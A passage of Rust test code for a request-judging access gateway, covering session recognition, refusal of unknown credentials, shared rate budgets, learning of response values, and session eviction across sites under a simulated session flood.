            let site = site(&format!(r#","mode":"enforce","objects":{objects}"#));
            let fake = FakeJev::new();
            fake.answer("DENY", "BENIGN");
            let judge = judge(&fake);
            confirm_identity(&judge, &site, "doctor-a");
            judge.observe(
                &site,
                &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
            );
            let mut rows = Vec::new();
            for (now_ms, method, path) in [
                (1_000, "DELETE", "/api/patients/7005"),
                (2_000, "GET", "/api/patients"),
                (3_000, "POST", "/api/patients/7005"),
                // An id never shown to the session: judged by Jev, so its state is compared too.
                (4_000, "DELETE", "/api/patients/7009"),
            ] {
                let verdict = judge
                    .judge(&site, &call_as(method, path, "doctor-a", now_ms))
                    .await;
                let mut row = serde_json::to_value(&verdict.record).unwrap();
                row["at_millis"] = json!(0);
                row["trace"]["timing"] = json!({});
                if let Some(jev) = row
                    .get_mut("jev")
                    .and_then(serde_json::Value::as_object_mut)
                {
                    jev.remove("millis");
                }
                rows.push(row);
            }
            records.push(rows);
        }
        assert_eq!(records[0].len(), records[1].len());
        assert!(
            records[0].iter().any(|row| row["jev"]["state"].is_string()),
            "at least one judgement must reach Jev, or the comparison proves nothing"
        );
        for (left, right) in records[0].iter().zip(&records[1]) {
            assert_eq!(left["jev"]["state"], right["jev"]["state"]);
            assert_eq!(left["decision_path"], right["decision_path"]);
            assert!(left["trace"].get("function").is_none());
            assert!(right["trace"].get("function").is_none());
        }
    }

    #[test]
    fn a_session_that_an_answer_issues_records_the_address_that_created_it() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        // The answer issues a credential: the session it creates is recorded under the address it was made
        // from. A refused response starts no session at all (docs/07 section 7.4.6).
        let observed = judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "2001:db8:1:2::9",
                location: None,
                issued_credential: Some("fresh"),
                method: "POST",
                path: "/login",
                status: 200,
                content_type: Some("application/json"),
                body: b"{}",
                now_ms: 1_001,
                sent: &[],
                typed: &[],
                echo: &[],
                skip_learning: false,
                password: false,
                delivery: Delivery::Answer,
            },
        );
        assert!(observed.issued_session.is_some());
        let id = judge.session_key(site.name(), "fresh");
        let site_entry = judge.site(site.name());
        let inner = site_entry.lock();
        // Any address of the same /64 is the same origin; another /64 is not.
        assert_eq!(
            inner.store.origin_of(&id, 1_001),
            Some(judge.origin_key("2001:db8:1:2:f::1"))
        );
        assert_ne!(
            inner.store.origin_of(&id, 1_001),
            Some(judge.origin_key("2001:db8:1:3::9"))
        );
    }

    /// A request off an entry that carries a credential no session holds is refused without a Jev call,
    /// without any context, and the record says the credential was unrecognized (docs/01 section 1.4).
    #[tokio::test]
    async fn an_unrecognized_credential_is_refused_off_an_entry() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        for (path, query) in [
            ("/metrics", None),
            ("/api/admin/export", None),
            ("/users/alice", None),
            ("/api/patients/8", Some("q=word1x")),
        ] {
            let verdict = judge
                .judge(&site, &get(path, query, Some("made-up"), 1_000))
                .await;
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::NoSession,
                "{path}"
            );
            assert!(!verdict.forward, "{path}");
            assert_eq!(verdict.refuse_status, 401, "{path}");
            assert!(verdict.record.session.is_empty(), "{path}");
            assert!(verdict.record.trace.unrecognized_credential, "{path}");
        }
        assert_eq!(fake.calls(), 0);
        assert_eq!(judge.session_count(), 0);
    }

    /// On an entry an unrecognized credential is judged as its address: the record names the address
    /// context, and the Jev calls draw on the address's budget.
    #[tokio::test]
    async fn an_unrecognized_credential_on_an_entry_is_judged_as_its_address() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"address_calls_per_minute":1}"#);
        let first = judge
            .judge(
                &site,
                &get("/login", Some("name=first1"), Some("made-up"), 0),
            )
            .await;
        assert!(first.forward);
        assert_eq!(first.record.context, Some(ContextKind::Address));
        assert!(first.record.trace.unrecognized_credential);
        assert!(first.record.session.is_empty());
        let second = judge
            .judge(
                &site,
                &get("/login", Some("name=second1"), Some("made-up-2"), 1_000),
            )
            .await;
        assert!(!second.forward);
        assert_eq!(second.refuse_status, 429);
        assert_eq!(fake.calls(), 1);
    }

    /// An answer to a request off an entry recognizes nothing, whatever its status.
    #[tokio::test]
    async fn an_origin_2xx_off_an_entry_recognizes_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &Observation {
                path: "/metrics",
                status: 200,
                ..list_response("made-up", 0)
            },
        );
        assert_eq!(judge.session_count(), 0);
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("made-up"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
    }

    /// A response the gateway would refuse recognizes no credential: not on an entry of a site without a
    /// user identity position, not with a user declared on a site that has one, and not the credential it
    /// issues (docs/07 section 7.4.6).
    #[tokio::test]
    async fn a_would_block_response_recognizes_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let open = site(r#","mode":"observe""#);
        let identity = identity_site();
        judge.observe(
            &open,
            &Observation {
                would_block: true,
                path: "/login",
                body: b"{}",
                ..list_response("made-up-1", 0)
            },
        );
        judge.observe(
            &identity,
            &Observation {
                would_block: true,
                ..home_for("made-up-2", br#"{"doctor":{"id":"DR-A"}}"#)
            },
        );
        judge.observe(
            &open,
            &Observation {
                would_block: true,
                credential: None,
                issued_credential: Some("made-up-3"),
                path: "/login",
                body: b"{}",
                ..list_response("unused", 0)
            },
        );
        assert_eq!(judge.session_count(), 0);
        for credential in ["made-up-1", "made-up-2", "made-up-3"] {
            let verdict = judge
                .judge(
                    &open,
                    &get("/api/patients/7", None, Some(credential), 1_000),
                )
                .await;
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::NoSession,
                "{credential}"
            );
        }
        assert_eq!(fake.calls(), 0);
    }

    /// A held login is not claimed by an answer the gateway would refuse: the login stays held, and the
    /// credential it issued takes it on the next request (docs/01 section 1.7).
    #[tokio::test]
    async fn a_would_block_entry_response_claims_no_held_login() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let before = judge.session_count();
        judge.observe(
            &site,
            &Observation {
                would_block: true,
                ..list_response(LOGIN_TOKEN, 1)
            },
        );
        assert_eq!(
            judge.session_count(),
            before,
            "the refused answer starts no session"
        );
        let basket = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 2))
            .await;
        let traced = basket.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
        assert_eq!(basket.record.decision_path, DecisionPath::FastAllow);
    }

    /// An unrecognized credential's request on an entry notes what it sent in its address too, so the
    /// address's own response does not teach the address an echoed reference (docs/01 section 1.4 step 8).
    #[tokio::test]
    async fn an_unrecognized_entry_request_notes_what_it_sent_in_the_address_context() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        // The allow cache is off, so the later request is judged rather than answered from the first one's allow.
        let site = site(
            r#","mode":"enforce","advanced":{"allow_cache_minutes":0},"objects":{"classes":[{"id":"doctor","name":"医生"}],"slots":[{"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"}]}"#,
        );
        let request = judge
            .judge(
                &site,
                &get(
                    "/api/home",
                    Some("patient_id=P-0000099"),
                    Some("made-up"),
                    1_000,
                ),
            )
            .await;
        assert!(request.forward);
        judge.observe(
            &site,
            &Observation {
                client: "10.0.0.9",
                ..answered(&request, "/api/home", br#"{"id":"P-0000099"}"#, "made-up")
            },
        );
        let later = judge
            .judge(
                &site,
                &get("/api/home", Some("patient_id=P-0000099"), None, 2_000),
            )
            .await;
        assert_eq!(
            later.record.decision_path,
            DecisionPath::JevAllow,
            "the echoed reference was not learned"
        );
    }

    /// On a site without a user identity position, an entry the origin answers with 2xx recognizes the
    /// credential, and a later request without values is fast allowed.
    #[tokio::test]
    async fn an_entry_2xx_recognizes_a_credential_on_a_site_without_user_identity() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        assert_eq!(judge.session_count(), 1);
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert!(!verdict.record.trace.unrecognized_credential);
        assert_eq!(fake.calls(), 0);
    }

    /// On a site with a user identity position, an entry's 2xx that declares no user recognizes nothing.
    #[tokio::test]
    async fn an_entry_2xx_does_not_recognize_on_a_user_identity_site() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        judge.observe(
            &site,
            &Observation {
                path: "/login",
                body: b"{}",
                ..list_response("alice", 0)
            },
        );
        // Only the address's context of the answer exists: the credential has no session.
        assert_eq!(judge.session_count(), 1);
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
        assert_eq!(verdict.refuse_status, 401);
        assert_eq!(fake.calls(), 0);
    }

    /// A request without a credential off an entry is refused with nothing kept: it sends nothing a credential
    /// could later take, and starts no address context, so an observed refusal of it leaves the store as it was
    /// (docs/01 section 1.2).
    #[tokio::test]
    async fn a_request_without_a_credential_off_an_entry_sends_nothing_and_starts_no_context() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let open = site(r#","mode":"observe""#);
        let before = judge.session_count();
        let early = judge
            .judge(&open, &get("/api/patients/P-0000099", None, None, 1_000))
            .await;
        assert!(early.forward, "observe mode forwards the attempt");
        assert_eq!(early.record.decision_path, DecisionPath::NoSession);
        assert!(early.sent.is_empty(), "no value waits for a credential");
        judge.observe(
            &open,
            &Observation {
                would_block: true,
                credential: None,
                client: "10.0.0.9",
                sent: &early.sent,
                echo: &early.echo,
                path: "/api/patients/P-0000099",
                body: br#"{"id":"P-0000099"}"#,
                ..list_response("", 1_000)
            },
        );
        assert_eq!(
            judge.session_count(),
            before,
            "no address context is started"
        );
    }

    /// A truncated entry request that sends more tokens than [`TOKENS_MAX`] skips learning only
    /// for its own address response; a subsequent response to the address learns as usual.
    #[tokio::test]
    async fn a_request_too_long_to_record_skips_learning_only_for_its_own_address_response() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let open = site(r#","mode":"enforce""#);
        let body = (0..=TOKENS_MAX)
            .map(|index| format!("t{index}"))
            .collect::<Vec<_>>()
            .join(" ");
        let upload = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("text/plain"),
            body: body.as_bytes(),
            ..get("/login", None, Some("late"), 1_000)
        };
        let verdict = judge.judge(&open, &upload).await;
        assert!(verdict.forward);
        assert!(verdict.skip_learning);
        let seen = judge.observe(
            &open,
            &Observation {
                credential: None,
                client: "10.0.0.9",
                sent: &verdict.sent,
                typed: &verdict.typed,
                echo: &verdict.echo,
                skip_learning: verdict.skip_learning,
                password: verdict.password,
                delivery: Delivery::Answer,
                path: "/login",
                body: br#"{"items":[{"id":"P-0000066"}]}"#,
                ..list_response("", 1_500)
            },
        );
        assert_eq!(
            seen.new_values, 0,
            "the response to the oversized truncated request teaches nothing"
        );
        let later = judge.observe(
            &open,
            &Observation {
                credential: None,
                client: "10.0.0.9",
                path: "/login",
                body: br#"{"items":[{"id":"P-0000066"}]}"#,
                ..list_response("", 2_000)
            },
        );
        assert_eq!(
            later.new_values, 1,
            "a later response to the same address learns as usual"
        );
    }

    /// On a site with a user identity position, an entry that declares a role and no user recognizes nothing:
    /// only a user the response declares starts the session (docs/01 section 1.2, rule S3).
    #[tokio::test]
    async fn an_entry_that_declares_only_a_role_does_not_recognize_on_a_user_identity_site() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        judge.observe(&site, &home_for("alice", br#"{"role":"admin"}"#));
        assert_eq!(
            judge.session_count(),
            1,
            "only the address's context of the answer exists"
        );
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
        assert_eq!(fake.calls(), 0);
    }

    /// A page that holds an expired token logs in again. On a site with a user identity position, a login
    /// answer that declares no user does not recognize the old credential, so the login it sends is held as
    /// usual and the new token binds on its next request (docs/01 sections 1.2 and 1.7, rule R8).
    #[tokio::test]
    async fn a_login_sent_with_an_old_unrecognized_credential_still_holds_its_login() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(
            &site,
            &Observation {
                credential: Some("expired"),
                ..json_login(body.as_bytes(), "10.0.0.1", 0)
            },
        );
        let bound = judge
            .judge(&site, &get("/metrics", None, Some(LOGIN_TOKEN), 1_000))
            .await;
        let traced = bound.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
    }

    /// On a site with a user identity position, a response on an entry that declares a user recognizes the
    /// credential, and the session carries the identity the response declares.
    #[tokio::test]
    async fn an_identity_response_recognizes_the_credential() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        judge.observe(&site, &home_for("alice", br#"{"doctor":{"id":"DR-A"}}"#));
        assert_eq!(judge.session_count(), 1);
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("alice"), 1_000))
            .await;
        assert_ne!(verdict.record.decision_path, DecisionPath::NoSession);
        assert!(
            identity_of(&verdict.record).is_some(),
            "the declared identity is carried"
        );
    }

    /// A user reference the request itself sent is not a user the response declares: an answer that
    /// echoes it recognizes nothing.
    #[tokio::test]
    async fn an_echoed_user_does_not_recognize() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = identity_site();
        let request = judge
            .judge(
                &site,
                &get(
                    "/api/home",
                    Some("doctor_id=P-0000099"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(request.forward);
        judge.observe(
            &site,
            &Observation {
                client: "10.0.0.9",
                ..answered(
                    &request,
                    "/api/home",
                    br#"{"doctor":{"id":"P-0000099"}}"#,
                    "alice",
                )
            },
        );
        assert_eq!(
            judge.session_count(),
            1,
            "only the address's context exists"
        );
        let verdict = judge
            .judge(&site, &get("/metrics", None, Some("alice"), 2_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
    }

    /// A JSON login binds on the first request of its credential, whatever its path (docs/01 section 1.7):
    /// the values the login returned are known to the session from then on.
    #[tokio::test]
    async fn a_login_binds_on_the_first_request_wherever_it_lands() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        judge.observe(
            &site,
            &json_login(login_body(LOGIN_TOKEN, 6).as_bytes(), "10.0.0.1", 0),
        );
        let basket = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 1))
            .await;
        let traced = basket.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
        assert_eq!(basket.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    /// A recognized session is judged as before: a seen value is fast allowed, an unseen one goes to Jev,
    /// an allow is cached for the next identical request, and a denial is never cached.
    #[tokio::test]
    async fn a_recognized_session_is_judged_as_before() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let seen = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert_eq!(seen.record.decision_path, DecisionPath::FastAllow);
        assert!(!seen.record.trace.unrecognized_credential);
        let allowed = judge
            .judge(
                &site,
                &get("/api/search", Some("q=word1x"), Some("alice"), 2_000),
            )
            .await;
        assert_eq!(allowed.record.decision_path, DecisionPath::JevAllow);
        let cached = judge
            .judge(
                &site,
                &get("/api/search", Some("q=word1x"), Some("alice"), 3_000),
            )
            .await;
        assert_eq!(cached.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(fake.calls(), 1);
        fake.answer("DENY", "BENIGN");
        for now in [4_000, 5_000] {
            let denied = judge
                .judge(
                    &site,
                    &get("/api/search", Some("q=word2x"), Some("alice"), now),
                )
                .await;
            assert_eq!(denied.record.decision_path, DecisionPath::JevDeny);
            assert!(!denied.forward);
        }
        assert_eq!(fake.calls(), 3);
    }

    /// The answer that starts a session by an entry (S4) echoes a value the request sent: the value is not
    /// learned, as an echo of the request's own values never is.
    #[tokio::test]
    async fn the_first_request_of_a_new_session_notes_what_it_sent() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let request = judge
            .judge(
                &site,
                &get("/login", Some("q=P-0000099"), Some("alice"), 1_000),
            )
            .await;
        assert!(request.forward);
        judge.observe(
            &site,
            &Observation {
                client: "10.0.0.9",
                ..answered(&request, "/login", br#"{"q":"P-0000099"}"#, "alice")
            },
        );
        let later = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 2_000),
            )
            .await;
        assert_eq!(
            later.record.decision_path,
            DecisionPath::JevAllow,
            "the echo taught nothing"
        );
        assert_eq!(fake.calls(), 2);
    }

    /// Holding one site's lock never blocks another site's judging, Jev calls, allow caching,
    /// response learning, session counting, or even new-session creation when the table is full.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn a_busy_site_does_not_hold_up_another_sites_judging_or_learning() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = Arc::new(judge(&fake));
        let busy = site(r#","mode":"enforce""#);
        let free = other_site();
        confirm(&judge, &busy, "alice");

        // Hold `busy`'s mutex on another OS thread across every operation on `free`. If `free`
        // ever waited on `busy`'s lock, this task would deadlock and hit the timeout.
        let (locked_tx, locked_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel();
        let j_busy = Arc::clone(&judge);
        let busy_name = busy.name().to_owned();
        let holder = std::thread::spawn(move || {
            let entry = j_busy.site(&busy_name);
            let _held = entry.lock();
            locked_tx.send(()).unwrap();
            release_rx.recv().unwrap();
        });
        locked_rx.recv().unwrap();

        let work = async {
            let observed = judge.observe(&free, &list_response("bob", 100));
            assert_eq!(observed.new_values, 5);

            let fast = judge
                .judge(&free, &get("/api/patients/7", None, Some("bob"), 200))
                .await;
            assert_eq!(fast.record.decision_path, DecisionPath::FastAllow);

            let jev = judge
                .judge(
                    &free,
                    &get("/api/search", Some("q=unseen1"), Some("bob"), 300),
                )
                .await;
            assert_eq!(jev.record.decision_path, DecisionPath::JevAllow);

            let cached = judge
                .judge(
                    &free,
                    &get("/api/search", Some("q=unseen1"), Some("bob"), 400),
                )
                .await;
            assert_eq!(cached.record.decision_path, DecisionPath::CachedAllow);

            let no_session = judge
                .judge(&free, &get("/metrics", None, Some("stranger"), 500))
                .await;
            assert_eq!(no_session.record.decision_path, DecisionPath::NoSession);
            assert_eq!(judge.session_count(), 2);
        };
        tokio::time::timeout(Duration::from_secs(2), work)
            .await
            .expect("free site must not wait on busy site's lock");

        release_tx.send(()).unwrap();
        holder.join().unwrap();
    }

    /// Even when a busy site has filled the global session table and is currently holding its lock,
    /// another site still creates and uses sessions without waiting on the busy site's lock.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn a_full_busy_site_does_not_block_another_site_from_making_sessions() {
        let fake = FakeJev::new();
        let judge = Arc::new(judge(&fake));
        let busy = site(r#","mode":"enforce""#);
        let free = other_site();

        {
            let busy_entry = judge.site(busy.name());
            let mut guard = busy_entry.lock();
            let before = guard.store.len();
            let origin = judge.origin_key("10.0.0.1");
            for i in 0..SESSIONS_MAX {
                let id = judge.session_key(busy.name(), &format!("flood-{i}"));
                guard.store.session(id, origin, 1_000 + i as u64);
            }
            judge.sync_store(before, &mut guard.store);
            assert_eq!(judge.session_count(), SESSIONS_MAX);

            // While `busy`'s lock is still held at capacity, `free` must not block or deadlock.
            judge.observe(&free, &list_response("bob", 50_000));
            assert!(judge.session_count() >= SESSIONS_MAX);
        }

        // Once `busy` is unlocked, the next insertion triggers global eviction back to SESSIONS_MAX.
        confirm(&judge, &free, "carol");
        assert_eq!(judge.session_count(), SESSIONS_MAX);
    }

    /// Two sites share the global Jev call budget for the same credential (docs/02 section 2.5),
    /// while keeping their learned contexts and site locks isolated.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn simultaneous_requests_on_two_sites_spend_one_shared_credential_budget() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = Arc::new(judge(&fake));
        let emr = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":3}"#);
        let clinic = SiteSpec::from_json(
            r#"{"name":"clinic","hosts":["clinic.test"],"origin":"http://o:2","session":{"cookie":"SID"},
               "entries":["/login","/api/home"],"mode":"enforce","advanced":{"session_calls_per_minute":3}}"#,
        )
        .unwrap();
        confirm(&judge, &emr, "alice");
        confirm(&judge, &clinic, "alice");

        let mut handles = Vec::new();
        for idx in 0..4u64 {
            let j = Arc::clone(&judge);
            let s = if idx % 2 == 0 {
                emr.clone()
            } else {
                clinic.clone()
            };
            handles.push(tokio::spawn(async move {
                let query = format!("q=shared{idx}x");
                j.judge(&s, &get("/api/search", Some(&query), Some("alice"), 2_000))
                    .await
            }));
        }
        let mut allowed = 0usize;
        let mut limited = 0usize;
        for handle in handles {
            let verdict = handle.await.unwrap();
            if verdict.forward {
                allowed += 1;
            } else if verdict.refuse_status == 429 {
                limited += 1;
            }
        }
        assert_eq!(allowed, 3);
        assert_eq!(limited, 1);
        assert_eq!(fake.calls(), 3);
    }

    /// A reloaded `SiteSpec` with the same site name shares the existing session store with any
    /// in-flight response observation.
    #[tokio::test]
    async fn a_same_name_config_update_shares_context_with_an_in_flight_response() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let v1 = site(r#","mode":"observe""#);
        let v2 = site(r#","mode":"enforce","advanced":{"allow_cache_minutes":5}"#);
        confirm(&judge, &v1, "alice");
        judge.observe(&v1, &list_response("alice", 10));
        let verdict = judge
            .judge(&v2, &get("/api/patients/7", None, Some("alice"), 20))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
    }

    /// When global eviction drops a session between requests (or mid-flight), judging does not
    /// silently restore an empty session for that credential.
    #[tokio::test]
    async fn global_eviction_can_detach_a_busy_session_without_restoring_it() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let clinic = other_site();

        confirm_from(&judge, &emr, "alice", "10.0.0.1");
        let alice_id = judge.session_key(emr.name(), "alice");

        // Give `clinic` unique origins (1 session each, matching `emr`'s 1 session for `10.0.0.1`)
        // with newer `last_ms`, so `alice` is globally oldest and evicted when `clinic` inserts the
        // SESSIONS_MAX-th session.
        {
            let clinic_entry = judge.site(clinic.name());
            let mut guard = clinic_entry.lock();
            let before = guard.store.len();
            for i in 0..(SESSIONS_MAX - 1) {
                let id = judge.session_key(clinic.name(), &format!("u-{i}"));
                let origin = judge.origin_key(&format!("10.1.{}.{}:0", i / 250, i % 250));
                guard.store.session(id, origin, 5_000 + i as u64);
            }
            judge.sync_store(before, &mut guard.store);
        }
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        // One more session on `clinic` evicts the globally oldest session (`alice` on `emr`).
        confirm_from(&judge, &clinic, "overflow", "10.2.0.1");
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        assert!(
            !judge
                .site(emr.name())
                .lock()
                .store
                .contains(&alice_id, 6_000)
        );

        // A subsequent non-entry request for `alice` must be refused as NoSession and must not
        // restore `alice` into `emr`.
        let verdict = judge
            .judge(&emr, &get("/metrics", None, Some("alice"), 6_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
        assert_eq!(verdict.refuse_status, 401);
        assert!(
            !judge
                .site(emr.name())
                .lock()
                .store
                .contains(&alice_id, 6_000)
        );
    }

    /// An entry 2xx response observed after another site globally evicted the session creates a
    /// fresh session for the credential on the entry site while respecting `SESSIONS_MAX`.
    #[test]
    fn an_entry_response_keeps_its_session_when_another_site_evicts_it() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let clinic = other_site();

        confirm_from(&judge, &emr, "alice", "10.0.0.1");
        let alice_id = judge.session_key(emr.name(), "alice");
        {
            let clinic_entry = judge.site(clinic.name());
            let mut guard = clinic_entry.lock();
            let before = guard.store.len();
            for i in 0..SESSIONS_MAX {
                let id = judge.session_key(clinic.name(), &format!("u-{i}"));
                let origin = judge.origin_key(&format!("10.3.{}.{}", i / 250, i % 250));
                guard.store.session(id, origin, 5_000 + i as u64);
            }
            judge.sync_store(before, &mut guard.store);
        }
        // Trigger global eviction via `clinic` so `alice` is evicted.
        confirm_from(&judge, &clinic, "overflow", "10.4.0.1");
        assert!(
            !judge
                .site(emr.name())
                .lock()
                .store
                .contains(&alice_id, 6_000)
        );

        // An entry 2xx response for `alice` on `emr` re-recognizes and keeps her session.
        judge.observe(
            &emr,
            &Observation {
                path: "/login",
                body: br#"{"items":[{"id":"7"}]}"#,
                ..list_response("alice", 6_001)
            },
        );
        assert!(
            judge
                .site(emr.name())
                .lock()
                .store
                .contains(&alice_id, 6_001)
        );
        assert_eq!(judge.session_count(), SESSIONS_MAX);
    }

    /// Concurrent multi-site judge + observe traffic keeps per-site learning isolated and accurate.
    #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
    async fn concurrent_multi_site_requests_keep_sessions_and_contexts_isolated() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = Arc::new(judge(&fake));
        let sites: Vec<SiteSpec> = (0..4)
            .map(|i| {
                SiteSpec::from_json(&format!(
                    r#"{{"name":"s-{i}","hosts":["s-{i}.test"],"origin":"http://o:{i}","session":{{"cookie":"SID"}},"entries":["/login","/api/patients"],"mode":"enforce"}}"#
                ))
                .unwrap()
            })
            .collect();

        let mut handles = Vec::new();
        for (idx, s) in sites.into_iter().enumerate() {
            let j = Arc::clone(&judge);
            handles.push(tokio::spawn(async move {
                let cred = "shared-cred";
                let seen_id = 100 + idx;
                let other_id = 100 + ((idx + 1) % 4);
                let body = format!(r#"{{"items":[{{"id":"{seen_id}"}}]}}"#);
                j.observe(
                    &s,
                    &Observation {
                        path: "/api/patients",
                        body: body.as_bytes(),
                        ..list_response(cred, 1_000)
                    },
                );
                for step in 0..20u64 {
                    let allowed = j
                        .judge(
                            &s,
                            &get(
                                &format!("/api/patients/{seen_id}"),
                                None,
                                Some(cred),
                                2_000 + step,
                            ),
                        )
                        .await;
                    assert_eq!(allowed.record.decision_path, DecisionPath::FastAllow);
                    let blocked = j
                        .judge(
                            &s,
                            &get(
                                &format!("/api/patients/{other_id}"),
                                None,
                                Some(cred),
                                2_000 + step,
                            ),
                        )
                        .await;
                    assert!(!blocked.forward);
                }
            }));
        }
        for handle in handles {
            handle.await.unwrap();
        }
        assert_eq!(judge.session_count(), 4);
    }

    /// When a busy site holds its lock with a large single-origin flood filling the global table,
    /// creating a new session on another unlocked site defers eviction rather than evicting that
    /// site's smaller-origin normal session. Once the busy site unlocks, eviction drops sessions
    /// from the globally largest origin.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn a_busy_large_origin_site_does_not_evict_a_smaller_origin_session_on_another_site() {
        let fake = FakeJev::new();
        let judge = Arc::new(judge(&fake));
        let busy = site(r#","mode":"enforce""#);
        let free = other_site();

        // Normal user session on `free` from a small origin (1 session).
        confirm_from(&judge, &free, "bob", "10.0.0.2");
        let bob_id = judge.session_key(free.name(), "bob");

        // Fill the remaining SESSIONS_MAX - 1 slots on `busy` from one large origin and keep
        // `busy`'s lock held on another OS thread.
        let (locked_tx, locked_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel();
        let j_busy = Arc::clone(&judge);
        let busy_name = busy.name().to_owned();
        let holder = std::thread::spawn(move || {
            let entry = j_busy.site(&busy_name);
            let mut guard = entry.lock();
            let before = guard.store.len();
            let flood_origin = j_busy.origin_key("10.0.0.1");
            for i in 0..(SESSIONS_MAX - 1) {
                let id = j_busy.session_key(&busy_name, &format!("flood-{i}"));
                guard.store.session(id, flood_origin, 2_000 + i as u64);
            }
            j_busy.sync_store(before, &mut guard.store);
            locked_tx.send(()).unwrap();
            release_rx.recv().unwrap();
        });
        locked_rx.recv().unwrap();
        assert_eq!(judge.session_count(), SESSIONS_MAX);

        // Creating a session on `free` must neither wait on `busy` nor evict `bob` (whose origin
        // has count 1 vs `10.0.0.1`'s SESSIONS_MAX - 1).
        confirm_from(&judge, &free, "carol", "10.0.0.3");
        let carol_id = judge.session_key(free.name(), "carol");
        assert_eq!(judge.session_count(), SESSIONS_MAX + 1);
        {
            let free_entry = judge.site(free.name());
            let guard = free_entry.lock();
            assert!(
                guard.store.contains(&bob_id, 50_000),
                "smaller-origin session on free site must not be evicted"
            );
            assert!(guard.store.contains(&carol_id, 50_000));
        }

        // Release `busy`'s lock; the next session creation evicts from `busy`'s large origin and
        // preserves `free`'s smaller-origin sessions.
        release_tx.send(()).unwrap();
